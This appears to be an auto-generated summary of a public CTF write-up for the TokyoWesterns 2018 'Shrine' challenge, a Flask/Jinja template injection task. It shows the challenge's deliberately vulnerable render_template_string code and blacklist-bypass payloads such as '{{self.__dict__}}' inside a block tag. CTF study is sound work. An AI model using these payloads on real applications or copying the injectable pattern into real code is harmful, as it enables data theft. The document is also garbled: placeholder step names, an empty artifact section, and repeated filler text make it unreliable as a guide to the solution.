# Shrine (web, 190p, 58 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EA4FE7C407B9074A`
> Repository: p4-team/ctf
> Original path: 2018-09-01-tokyowesterns/web_shrine/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-09-01-tokyowesterns/web_shrine/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2018 09 01 Tokyowesterns
**Difficulty:** 

## Description

Public 2018 09 01 tokyowesterns write-up for Shrine (web, 190p, 58 solved).

## Concept

Public 2018 09 01 tokyowesterns write-up for Shrine (web, 190p, 58 solved).

## Objective

Reproduce the documented solution for Shrine (web, 190p, 58 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** shrine is translated as jinja in Japanese.

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import flask
import os

app = flask.Flask(__name__)
app.config['FLAG'] = os.environ.pop('FLAG')

@app.route('/')
def index():
    return open(__file__).read()

@app.route('/shrine/')
def shrine(shrine):
    def safe_jinja(s):
        s = s.replace('(', '').replace(')', '')
        blacklist = ['config', 'self']
        return ''.join(['{{% set {}=None%}}'.format(c) for c in blacklist])+s
    return flask.render_template_string(safe_jinja(shrine))

if __name__ == '__main__':
    app.run(debug=True)
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
if 'self' in find_undeclared(node.body, ('self',)):
    ref = frame.symbols.declare_parameter('self')
    self.writeline('%s = TemplateReference(context)' % ref)
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** {%block kitku%} {{self}} {%endblock%}

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** {%block kitku%} {{self.__dict__}} {%endblock%}

## Source

- Repository: `p4-team/ctf`
- Path: `2018-09-01-tokyowesterns/web_shrine/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-09-01-tokyowesterns/web_shrine/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
